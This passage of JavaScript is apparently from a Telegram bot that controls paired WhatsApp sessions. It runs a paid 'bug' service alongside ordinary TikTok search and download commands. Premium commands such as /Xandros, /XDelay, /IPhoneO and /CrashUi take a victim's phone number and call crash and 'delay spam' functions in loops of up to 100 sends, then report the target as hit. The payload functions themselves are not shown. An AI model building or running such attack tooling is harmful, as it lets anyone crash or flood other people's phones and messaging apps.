ϟ Total Premium : ${Object.keys(loadPremium()).length} ID\`\`\``

        Sanzope.sendMessage(chatId, errorMsg, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
})

Sanzope.onText(/\/listprem|listprem/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const premiumUsers = loadPremium()
    
    if (Object.keys(premiumUsers).length === 0) {
        return Sanzope.sendMessage(chatId, '❌ Tidak Ada Premium User', {
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    let listMsg = `🍷 LIST PREMIUM USER\n━━━━━━━━━━━━━━━━━━━━\n`
    let count = 1
    
    for (const [userId, data] of Object.entries(premiumUsers)) {
        const expireDate = new Date(data.expire)
        const now = new Date()
        const daysLeft = Math.ceil((expireDate - now) / (1000 * 60 * 60 * 24))
        const status = daysLeft > 0 ? `🟢 ${daysLeft}d` : '🔴 Expired'
        
        listMsg += `
ϟ Count : ${count}
ϟ UserID : <code>${userId}</code>
ϟ ExpireDate : ⏰ ${expireDate.toLocaleDateString('id-ID')}
ϟ Status : ${status}
━━━━━━━━━━━━━━━━━━━━`
        count++
        
        if (count > 50) {
            listMsg += `\n...dan ${Object.keys(premiumUsers).length - 50} user lainnya`
            break
        }
    }
    
    listMsg += `
ϟ Total : ${Object.keys(premiumUsers).length} user`
    
    Sanzope.sendMessage(chatId, listMsg, { 
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    })
})

Sanzope.onText(/\/reqpair|reqpair/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 REQUESTED PAIRING 」⊰―═⬡

ϟ Format Command : /reqpair 628xxx
ϟ Example Command : /reqpair 6281234567890
ϟ Note : Gunakan restartpair jika sesi sudah ada\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    let botNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(botNumber)) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (botNumber.length < 8) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Terlalu Pendek', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const sessionPath = `./sessions/device${botNumber}`
    const hasSession = fs.existsSync(sessionPath)
    
    if (hasSession) {
        return Sanzope.sendMessage(chatId, '⚠️ Session sudah ada, pakai /restartpair', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    connectToWhatsApp(botNumber, chatId).catch(error => {
        console.error("Error in reqpair:", error)
        Sanzope.sendMessage(chatId, `❌ Gagal: ${error.message}`, { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    })
})

Sanzope.onText(/\/restartpair|restartpair/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 RESTART PAIRING 」⊰―═⬡

ϟ Format Command : /restartpair 628xxx
ϟ Example Command : /restartpair 6281234567890
ϟ Note : Menghapus sesi lama dan membuat baru\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    let botNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(botNumber)) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const sessionPath = `./sessions/device${botNumber}`
    if (fs.existsSync(sessionPath)) {
        try {
            fs.rmSync(sessionPath, { recursive: true, force: true })
        } catch (error) {
            console.error("Error deleting session:", error)
        }
    }
    
    connectToWhatsApp(botNumber, chatId).catch(error => {
        console.error("Error in restartpair:", error)
        Sanzope.sendMessage(chatId, `❌ Gagal: ${error.message}`, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    })
})

Sanzope.onText(/\/speed|speed/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 SPEED EXAMPLE COMMAND 」⊰―═⬡

ϟ Current Speed : ${currentSpeed}ms
ϟ Format : /speed angka
ϟ Example : /speed 500
ϟ Info : Lower = Faster, Higher = Slower
ϟ Range : 10ms - 5000ms\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const speedInput = args[0]
    
    if (!/^\d+$/.test(speedInput)) {
        return Sanzope.sendMessage(chatId, '❌ Speed Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const speedValue = parseInt(speedInput)
    
    if (speedValue < 10 || speedValue > 5000) {
        const errorMsg = `\`\`\`javascript
⬡═―⊱「 SPEED OUT OF RANGE 」⊰―═⬡

ϟ Input : ${speedValue}ms
ϟ Min : 10ms Very Fast
ϟ Max : 5000ms Very Slow
ϟ Current : ${currentSpeed}ms\`\`\``

        return Sanzope.sendMessage(chatId, errorMsg, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    currentSpeed = speedValue
    saveSpeed(speedValue)
    
    const successMsg = `\`\`\`javascript
⬡═―⊱「 SPEED UPDATED 」⊰―═⬡

ϟ New Speed : ${speedValue}ms
ϟ Old Speed : ${loadSpeed()}ms
ϟ Status : Success
ϟ Note : Speed applied to all bug commands\`\`\``
    
    Sanzope.sendMessage(chatId, successMsg, { 
        parse_mode: 'Markdown',
        reply_to_message_id: msg.message_id
    })
})

Sanzope.onText(/\/Xandros|Xandros/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isPremium(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Premium Only Command', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 X-ANDROS TRAVAS 」⊰―═⬡

ϟ Format : /Xandros 628xxx
ϟ Example : /Xandros 6281234567890
ϟ Speed : ${currentSpeed}ms\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const targetNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(targetNumber) || targetNumber.length < 8) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (sessions.size === 0) {
        return Sanzope.sendMessage(chatId, '❌ WhatsApp Tidak Terhubung', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    Sanzope.sendMessage(chatId, `🪭 Xandros Sending ${targetNumber}...\n⏱️ Speed : ${currentSpeed}ms`, { 
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    }).then(statusMsg => {
        const statusMessageId = statusMsg.message_id
        
        setTimeout(async () => {
            try {
                const target = `${targetNumber}@s.whatsapp.net`
                const date = new Date().toLocaleDateString('id-ID')
                
                for (let i = 0; i < 100; i++) {
                    await CraashParms(sock, target)
                }
                
                const successMsg = `\`\`\`javascript
⬡═―⊱「 X-ANDROS TRAVAS 」⊰―═⬡

ϟ Target : ${targetNumber}
ϟ Speed : ${currentSpeed}ms
ϟ Status : Success
ϟ Date : ${date}
ϟ Session : ${sessions.size}\`\`\``

                Sanzope.editMessageText(successMsg, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown',
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: "🐾 > Numero", url: `https://wa.me/${targetNumber}` }]
                        ]
                    }
                })
                
            } catch (error) {
                console.error("Error:", error)
                Sanzope.editMessageText(`❌ Kesalahan : ${error.message}`, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown'
                })
            }
        }, 100)
    })
})

Sanzope.onText(/\/XDelay|XDelay/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isPremium(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Premium Only Command', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 X-DELAY ORIGINAL 」⊰―═⬡

ϟ Format : /XDelay 628xxx
ϟ Example : /XDelay 6281234567890
ϟ Speed : ${currentSpeed}ms\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const targetNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(targetNumber) || targetNumber.length < 8) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (sessions.size === 0) {
        return Sanzope.sendMessage(chatId, '❌ WhatsApp Tidak Terhubung', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    Sanzope.sendMessage(chatId, `🪭 XDelay Sending ${targetNumber}...\n⏱️ Speed : ${currentSpeed}ms`, { 
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    }).then(statusMsg => {
        const statusMessageId = statusMsg.message_id
        
        setTimeout(async () => {
            try {
                const target = `${targetNumber}@s.whatsapp.net`
                const date = new Date().toLocaleDateString('id-ID')
                
                for (let i = 0; i < 15; i++) {
                    await DelaySpamSanzope(sock, target)
                    await sleep(500)
                }
                
                const successMsg = `
⬡═―⊱「 X-DELAY ORIGINAL 」⊰―═⬡

ϟ Target : ${targetNumber}
ϟ Speed : ${currentSpeed}ms
ϟ Status : Success
ϟ Date : ${date}
ϟ Session : ${sessions.size}`

                Sanzope.editMessageText(successMsg, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown',
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: "🐾 > Numero", url: `https://wa.me/${targetNumber}` }]
                        ]
                    }
                })
                
            } catch (error) {
                console.error("Error:", error)
                Sanzope.editMessageText(`❌ Kesalahan : ${error.message}`, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown'
                })
            }
        }, 100)
    })
})

Sanzope.onText(/\/IPhoneO|IPhoneO/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isPremium(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Premium Only Command', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 CRASH IPHONE 」⊰―═⬡

ϟ Format : /IPhoneO 628xxx
ϟ Example : /IPhoneO 6281234567890
ϟ Speed : ${currentSpeed}ms\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const targetNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(targetNumber) || targetNumber.length < 8) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (sessions.size === 0) {
        return Sanzope.sendMessage(chatId, '❌ WhatsApp Tidak Terhubung', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    Sanzope.sendMessage(chatId, `🪭 IPhoneO Sending ${targetNumber}...\n⏱️ Speed : ${currentSpeed}ms`, { 
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    }).then(statusMsg => {
        const statusMessageId = statusMsg.message_id
        
        setTimeout(async () => {
            try {
                const target = `${targetNumber}@s.whatsapp.net`
                const date = new Date().toLocaleDateString('id-ID')
                
                for (let i = 0; i < 100; i++) {
                    await SanzopeIPhone(sock, target)
                    await sleep(500)
                }
                
                const successMsg = `\`\`\`javascript
⬡═―⊱「 CRASH IPHONE 」⊰―═⬡

ϟ Target : ${targetNumber}
ϟ Speed : ${currentSpeed}ms
ϟ Status : Success
ϟ Date : ${date}
ϟ Session : ${sessions.size}\`\`\``

                Sanzope.editMessageText(successMsg, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown',
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: "🐾 > Numero", url: `https://wa.me/${targetNumber}` }]
                        ]
                    }
                })
                
            } catch (error) {
                console.error("Error:", error)
                Sanzope.editMessageText(`❌ Kesalahan : ${error.message}`, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown'
                })
            }
        }, 100)
    })
})

Sanzope.onText(/\/CrashUi|CrashUi/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isPremium(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Premium Only Command', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const format = `\`\`\`javascript
⬡═―⊱「 CRASH UI 」⊰―═⬡

ϟ Format : /CrashUi 628xxx
ϟ Example : /CrashUi 6281234567890
ϟ Speed : ${currentSpeed}ms\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const targetNumber = args[0].replace(/[^0-9]/g, "")
    
    if (!/^\d+$/.test(targetNumber) || targetNumber.length < 8) {
        return Sanzope.sendMessage(chatId, '❌ Nomor Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (sessions.size === 0) {
        return Sanzope.sendMessage(chatId, '❌ WhatsApp Tidak Terhubung', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    Sanzope.sendMessage(chatId, `🪭 CrashUi Sending ${targetNumber}...\n⏱️ Speed : ${currentSpeed}ms`, { 
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    }).then(statusMsg => {
        const statusMessageId = statusMsg.message_id
        
        setTimeout(async () => {
            try {
                const target = `${targetNumber}@s.whatsapp.net`
                const date = new Date().toLocaleDateString('id-ID')
                
                for (let i = 0; i < 100; i++) {
                    await crashUi(target)
                    await sleep(500)
                }
                
                const successMsg = `\`\`\`javascript
⬡═―⊱「 CRASH UI 」⊰―═⬡

ϟ Target : ${targetNumber}
ϟ Speed : ${currentSpeed}ms
ϟ Status : Success
ϟ Date : ${date}
ϟ Session : ${sessions.size}\`\`\``

                Sanzope.editMessageText(successMsg, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown',
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: "🐾 > Numero", url: `https://wa.me/${targetNumber}` }]
                        ]
                    }
                })
                
            } catch (error) {
                console.error("Error:", error)
                Sanzope.editMessageText(`❌ Kesalahan : ${error.message}`, {
                    chat_id: chatId,
                    message_id: statusMessageId,
                    parse_mode: 'Markdown'
                })
            }
        }, 100)
    })
})

Sanzope.onText(/\/ping|ping/i, (msg) => {
    const chatId = msg.chat.id
    const userId = msg.from.id
    
    try {
        const sysInfo = getSystemInfo()
        const memoryUsage = process.memoryUsage()
        const memoryUsed = Math.round(memoryUsage.heapUsed / 1024 / 1024 * 100) / 100
        const memoryTotal = Math.round(memoryUsage.heapTotal / 1024 / 1024 * 100) / 100
        
        const pingMessage = `\`\`\`javascript
⬡═―⊱「 SYSTEM INFORMATION 」⊰―═⬡

ϟ ID : ${userId}
ϟ Premium : ${isPremium(userId) ? 'Yes' : 'No'}
ϟ Speed : ${currentSpeed}ms
ϟ Platform : ${sysInfo.platform}
ϟ CPU : ${sysInfo.cpuModel}
ϟ Cores : ${sysInfo.cpuCores}
ϟ System Memory : ${sysInfo.freeMem} / ${sysInfo.totalMem}
ϟ Process Memory : ${memoryUsed}MB / ${memoryTotal}MB
ϟ Uptime : ${sysInfo.uptime}
ϟ Node.js : ${sysInfo.nodeVersion}
ϟ Hostname : ${sysInfo.hostname}
ϟ User : ${sysInfo.userInfo}
ϟ Sessions : ${sessions.size}\`\`\``

        Sanzope.sendMessage(chatId, pingMessage, {
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    } catch (error) {
        console.error("Error in ping command:", error)
        
        const fallbackMessage = `\`\`\`javascript
⬡═―⊱「 SYSTEM INFORMATION 」⊰―═⬡

ϟ Your ID : <code>${userId}</code>
ϟ Premium : ${isPremium(userId) ? 'Yes' : 'No'}
ϟ Speed : ${currentSpeed}ms
ϟ Status : Online
ϟ Sessions : ${sessions.size}
ϟ Error : System info unavailable
ϟ Note : Running in container environment\`\`\``

        Sanzope.sendMessage(chatId, fallbackMessage, {
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
})

Sanzope.onText(/\/debug|debug/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    const mode = args[0]?.toLowerCase() || 'basic'
    
    Sanzope.sendMessage(chatId, '<blockquote>🔍 𝙿𝚁𝙾𝚂𝙴𝚂 𝙳𝙴𝙱𝚄𝙶 𝙰𝙽𝙰𝙻𝚈𝚂𝙸𝚂.....</blockquote>', {
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    }).then(async (statusMsg) => {
        try {
            const debugReport = await analyzeCode(mode)
            
            const debugMessage = `\`\`\`javascript
⬡═―⊱「 DEBUGGING ANLYSIS RESPONSE 」⊰―═⬡

ϟ Analysis Mode : ${mode.toUpperCase()}
ϟ File Analyzed : Sanzope.js
ϟ Analysis Time : ${new Date().toLocaleTimeString('id-ID')}
ϟ Uptime : ${Math.floor(process.uptime())}s
ϟ Memory Usage : ${Math.round(process.memoryUsage().heapUsed / 1024 / 1024)}MB
ϟ Sessions : ${sessions.size}
ϟ Premium Users : ${Object.keys(loadPremium()).length}
ϟ Current Speed : ${currentSpeed}ms

⬡═―⊱「 FUNCTION ANALYSIS 」⊰―═⬡

ϟ Total Functions : ${debugReport.functionAnalysis.total}
ϟ Used Functions : ${debugReport.functionAnalysis.used}
ϟ Unused Functions : ${debugReport.functionAnalysis.unused}
ϟ Arrow Functions : ${debugReport.functionAnalysis.arrow}

⬡═―⊱「 COMMAND ANALYSIS 」⊰―═⬡

ϟ Command Handlers : ${debugReport.commandAnalysis.handlers}
ϟ Owner Commands : ${debugReport.commandAnalysis.owner}
ϟ Premium Commands : ${debugReport.commandAnalysis.premium}
ϟ Public Commands : ${debugReport.commandAnalysis.public}

⬡═―⊱「 ERROR ANALYSIS 」⊰―═⬡

ϟ Try-Catch Blocks : ${debugReport.errorAnalysis.tryCatch}
ϟ Error Handlers : ${debugReport.errorAnalysis.handlers}
ϟ Console Logs : ${debugReport.errorAnalysis.logs}
ϟ Suspected Issues : ${debugReport.errorAnalysis.issues}

⬡═―⊱「 SESSIONS ANALYSIS 」⊰―═⬡

ϟ Session Functions : ${debugReport.sessionAnalysis.functions}
ϟ Session Variables : ${debugReport.sessionAnalysis.variables}
ϟ File Operations : ${debugReport.sessionAnalysis.fileOps}
ϟ Active Sessions : ${sessions.size}

⬡═―⊱「 RECOMENDATIONS FITURE 」⊰―═⬡

${debugReport.recommendations.map((rec, i) => `🪭 ${i + 1}. ${rec}`).join('\n')}

⬡═―⊱「 STATUS ANALYSIS DEBUGGING 」⊰―═⬡

ϟ Status : Completed
ϟ Time Taken : ${debugReport.timeTaken}ms
ϟ Issues Found : ${debugReport.issuesFound}
ϟ Recommendations : ${debugReport.recommendations.length}\`\`\``

            await Sanzope.editMessageText(debugMessage, {
                chat_id: chatId,
                message_id: statusMsg.message_id,
                parse_mode: 'Markdown'
            })
            
        } catch (error) {
            await Sanzope.editMessageText(`
⬡═―⊱「 DEBUGGING ANALYSIS ERROR 」⊰―═⬡

ϟ Error Type : ${error.name}
ϟ Error Message : ${error.message}
ϟ Error Stack : ${error.stack?.split('\n')[0] || 'No stack'}
ϟ Analysis Time : ${new Date().toLocaleTimeString('id-ID')}
ϟ Status : Online
ϟ Memory Usage : ${Math.round(process.memoryUsage().heapUsed / 1024 / 1024)}MB
ϟ Active Sessions : ${sessions.size}

⬡═―⊱「 RECOMENDATION FITURE 」⊰―═⬡

ϟ 1. Check file permissions
ϟ 2. Verify code syntax
ϟ 3. Restart bot if needed

⬡═―⊱「 STATUS ANALYSIS 」⊰―═⬡

ϟ Status : ❌ Failed
ϟ Time : ${new Date().toLocaleTimeString('id-ID')}
ϟ Action : Manual review required\`\`\``, {
                chat_id: chatId,
                message_id: statusMsg.message_id,
                parse_mode: 'Markdown'
            })
        }
    })
})

const tiktokCache = new Map();

Sanzope.onText(/^\/tiktoksearch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const keyword = match[1].trim();

  if (!keyword) {
    return Sanzope.sendMessage(
      chatId,
      "❌ Masukkan kata kunci!\nContoh: `/tiktoksearch Sanzope edit`",
      { parse_mode: "Markdown" }
    );
  }

  const loading = await Sanzope.sendMessage(chatId, "⸙ SEARCHING VIDEO TIKTOK......");

  try {
    const searchUrl = `https://www.tikwm.com/api/feed/search?keywords=${encodeURIComponent(keyword)}&count=5`;
    const res = await axios.get(searchUrl, { timeout: 20000 });
    const data = res.data;

    const videos =
      data.data?.videos ||
      data.data?.list ||
      data.data?.aweme_list ||
      data.data ||
      [];

    if (!Array.isArray(videos) || videos.length === 0) {
      await Sanzope.deleteMessage(chatId, loading.message_id).catch(() => {});
      return Sanzope.sendMessage(chatId, "⚠️ Tidak ada hasil ditemukan untuk kata kunci tersebut.");
    }

    const topVideos = videos.slice(0, 5);

    const uniqueKey = Math.random().toString(36).substring(2, 10);
    tiktokCache.set(uniqueKey, topVideos);

    const keyboard = topVideos.map((v, i) => {
      const title = (v.title || "Tanpa Judul").slice(0, 35);
      return [
        { text: `${i + 1}. ${title}`, callback_data: `tiktok|${uniqueKey}|${i}` },
      ];
    });

    await Sanzope.deleteMessage(chatId, loading.message_id).catch(() => {});
    await Sanzope.sendMessage(
      chatId,
      `⸙ Ditemukan *${topVideos.length}* hasil untuk:\n\`${keyword}\`\nPilih salah satu video di bawah ini:`,
      {
        parse_mode: "Markdown",
        reply_markup: { inline_keyboard: keyboard },
      }
    );
  } catch (err) {
    console.error("❌ TikTok Search Error:", err.message);
    await Sanzope.deleteMessage(chatId, loading.message_id).catch(() => {});
    Sanzope.sendMessage(chatId, "⚠️ Gagal mengambil hasil pencarian TikTok.");
  }
});
Sanzope.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  if (!data.startsWith("tiktok|")) return;

  await Sanzope.answerCallbackQuery(query.id, { text: "⏳ MENGUNDUH VIDEO SABAR  CUK LOADING....." });

  const [, cacheKey, indexStr] = data.split("|");
  const index = parseInt(indexStr, 10);

  const cached = tiktokCache.get(cacheKey);
  if (!cached || !cached[index]) {
    return Sanzope.sendMessage(chatId, "⚠️ Data video tidak ditemukan (cache kedaluwarsa).");
  }

  const v = cached[index];
  const author =
    v.author?.unique_id || v.author?.nickname || v.user?.unique_id || "unknown";
  const videoId = v.video_id || v.id || v.aweme_id || v.short_id || v.video?.id;
  const tiktokUrl = `https://www.tiktok.com/@${author}/video/${videoId}`;

  try {
    const res = await axios.post(
      "https://www.tikwm.com/api/",
      `url=${encodeURIComponent(tiktokUrl)}`,
      {
        headers: { "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8" },
        timeout: 30000,
      }
    );

    const result = res.data;
    if (!result || result.code !== 0 || !result.data) {
      throw new Error("Video tidak valid.");
    }

    const vid = result.data;
    const videoUrl = vid.play || vid.hdplay || vid.wmplay || vid.play_addr;

    const caption = `\`\`\`JavaScript
☀ Sanzz Searching\`\`\`
Video : *${vid.title || "Video TikTok"}*
Author : @${vid.author?.unique_id || "unknown"}
Likes : ${vid.digg_count || 0} 
Comment : ${vid.comment_count || 0}
[🌐 Lihat di TikTok](${tiktokUrl})`;

    await Sanzope.sendVideo(chatId, videoUrl, {
      caption,
      parse_mode: "Markdown",
    });

  } catch (err) {
    console.error("❌ Gagal download:", err.message);
    Sanzope.sendMessage(chatId, "⚠️ Gagal mengunduh video TikTok.");
  }
});

// Fungsi pembantu untuk melakukan trik forward dari bot sendiri
const forwardSelf = async (chatId, text, replyToId) => {
    try {
        // 1. Kirim pesan asli (ini yang nanti akan di-forward)
        const tempMsg = await Sanzope.sendMessage(chatId, text, { 
            parse_mode: 'Markdown',
            // Kita tidak perlu reply_to di sini agar pesan aslinya 'bersih'
        });

        // 2. Forward pesan yang baru saja dikirim tadi ke chat yang sama
        await Sanzope.forwardMessage(chatId, chatId, tempMsg.message_id);

        // 3. Hapus pesan asli (tempMsg) agar user hanya melihat hasil forward-nya
        await Sanzope.deleteMessage(chatId, tempMsg.message_id);
        
        // Opsional: Jika ingin mereply pesan user, forwardMessage tidak mendukung reply_to secara langsung
        // Tapi label "Forwarded from [Bot Name]" akan otomatis muncul.
    } catch (e) {
        console.error("Gagal Forward:", e);
    }
}

Sanzope.onText(/\/addtitit|addtitit/i, async (msg) => { // Tambahkan 'async' di sini
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    // --- KONDISI 1: TAMPILAN MENU AWAL ---
    if (args.length === 0) {
        const premiumUsers = loadPremium()
        const format = `\`\`\`javascript
⬡═―⊱「 ADDPREM EXAMPLE COMMAND 」⊰―═⬡

⇱ Format Command : /addprem ID 999
⇱ Example : /addprem 123456789 30
⇱ Premium Aktif : ${Object.keys(premiumUsers).length} ID\`\`\``

        return forwardSelf(chatId, format, msg.message_id);
    }
    
    // --- KONDISI 2: INPUT TIDAK LENGKAP ---
    if (args.length === 1) {
        const userId = args[0]
        if (!/^\d+$/.test(userId)) {
            return Sanzope.sendMessage(chatId, '❌ ID Tidak Valid', { parse_mode: 'HTML' })
        }
        
        const format = `\`\`\`javascript
⬡═―⊱「 INPUT TIDAK LENGKAP 」⊰―═⬡

⇱ ID Telegram : ${userId}
⇱ Hari : Tidak Valid
⇱ Format : /addprem ID Days\`\`\``

        return forwardSelf(chatId, format, msg.message_id);
    }
    
    const userId = args[0]
    const daysInput = args[1]
    
    if (!/^\d+$/.test(userId)) {
        return Sanzope.sendMessage(chatId, '❌ ID Tidak Valid', { parse_mode: 'HTML' })
    }
    
    const days = parseInt(daysInput)
    if (isNaN(days) || days < 1 || days > 9999) {
        return Sanzope.sendMessage(chatId, '❌ Days Tidak Valid 1-9999', { parse_mode: 'HTML' })
    }
    
    // --- KONDISI 3: BERHASIL ---
    try {
        const result = addPremium(userId, days)
        const expireDate = new Date(result.expire).toLocaleDateString('id-ID', {
            weekday: 'long', year: 'numeric', month: 'long', day: 'numeric', hour: '2-digit', minute: '2-digit'
        })
        
        const successMsg = `\`\`\`javascript
⬡═―⊱「 PREMIUM BERHASIL DITAMBAHKAN 」⊰―═⬡

ϟ ID : ${userId}
ϟ Durasi : ${days} Hari
ϟ Expire : ${expireDate}
ϟ Total Premium : ${Object.keys(loadPremium()).length} ID\`\`\``

        forwardSelf(chatId, successMsg, msg.message_id);
    } catch (error) {
        Sanzope.sendMessage(chatId, `❌ Gagal menambahkan premium\n${error.message}`, { parse_mode: 'HTML' })
    }
})


Sanzope.onText(/^\/tiktokdl(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const args = match[1]?.trim();

  if (!args)
    return Sanzope.sendMessage(
      chatId,
      "☇ Format: /tiktokdl https://example.com/"
    );

  let url = args;

  if (msg.entities) {
    for (const e of msg.entities) {
      if (e.type === "url") {
        url = msg.text.substring(e.offset, e.offset + e.length);
        break;
      }
    }
  }

